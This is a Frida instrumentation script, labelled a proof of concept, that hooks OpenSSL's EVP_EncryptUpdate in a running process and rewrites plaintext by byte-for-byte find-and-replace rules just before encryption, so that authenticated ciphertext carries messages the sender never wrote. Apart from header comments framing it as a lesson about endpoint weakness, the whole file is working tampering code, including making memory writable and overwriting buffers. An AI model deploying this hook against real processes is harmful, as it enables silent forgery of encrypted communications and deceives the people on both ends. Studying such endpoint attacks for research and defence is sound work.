// PoC 03: tampering with plaintext, Frida agent.
//
// Hooks EVP_EncryptUpdate() and rewrites the data just before OpenSSL
// encrypts it. Because the change happens before encryption, the
// ciphertext and, for an authenticated mode like GCM, the tag are computed
// over the changed data. A receiver decrypts it, the tag verifies, and it
// acts on a message the sender never wrote.
//
// This is the lesson of the PoC: encryption keeps a message secret and
// unforgeable to whoever is on the wire, but not to code running inside the
// endpoint. The endpoint is the weak point.
//
// Each rule replaces one byte sequence with another of the same length, so
// the plaintext stays the same size and OpenSSL's length accounting is
// untouched.

'use strict';

// [{ find: [bytes], replace: [bytes] }], filled in by configure().
let rules = [];

rpc.exports = {
    configure(options) {
        rules = (options.rules || []).map(rule => ({
            find: Array.from(rule.find),
            replace: Array.from(rule.replace),
        }));
    },
};

// Index of needle in haystack (both byte arrays), or -1.
function indexOf(haystack, needle, from) {
    outer:
    for (let i = from; i + needle.length <= haystack.length; i++) {
        for (let j = 0; j < needle.length; j++) {
            if (haystack[i + j] !== needle[j])
                continue outer;
        }
        return i;
    }
    return -1;
}

function printable(bytes) {
    return bytes.every(b => b >= 0x20 && b < 0x7f)
        ? '"' + String.fromCharCode(...bytes) + '"'
        : bytes.map(b => b.toString(16).padStart(2, '0')).join('');
}

// int EVP_EncryptUpdate(EVP_CIPHER_CTX *ctx, unsigned char *out, int *outl,
//                       const unsigned char *in, int inl)
const EVP_EncryptUpdate = Module.findGlobalExportByName('EVP_EncryptUpdate');
if (EVP_EncryptUpdate !== null) {
    Interceptor.attach(EVP_EncryptUpdate, {
        onEnter(args) {
            const input = args[3];
            const length = args[4].toInt32();
            if (input.isNull() || length <= 0 || rules.length === 0)
                return;

            const data = Array.from(new Uint8Array(input.readByteArray(length)));
            let changed = false;

            for (const rule of rules) {
                for (let at = indexOf(data, rule.find, 0); at !== -1;
                        at = indexOf(data, rule.find, at + rule.replace.length)) {
                    for (let j = 0; j < rule.replace.length; j++)
                        data[at + j] = rule.replace[j];
                    changed = true;
                    send({ at, from: printable(rule.find), to: printable(rule.replace) });
                }
            }

            if (changed) {
                // The buffer may be read-only (a string literal), so make
                // the pages it spans writable before overwriting it.
                Memory.protect(input, length, 'rw-');
                input.writeByteArray(data);
            }
        },
    });
    send({ installed: true });
}
